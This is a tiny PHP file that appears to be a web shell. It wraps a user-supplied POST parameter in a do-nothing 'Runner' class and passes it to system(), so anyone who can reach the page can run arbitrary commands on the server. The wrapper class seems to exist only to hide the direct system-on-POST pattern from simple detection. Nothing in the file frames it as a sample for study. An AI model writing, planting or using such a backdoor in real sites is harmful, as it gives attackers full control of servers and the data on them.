<?php
class Runner {
    function pass($x) {
        return $x;
    }
}
$r = new Runner();
system($r->pass($_POST['c']));
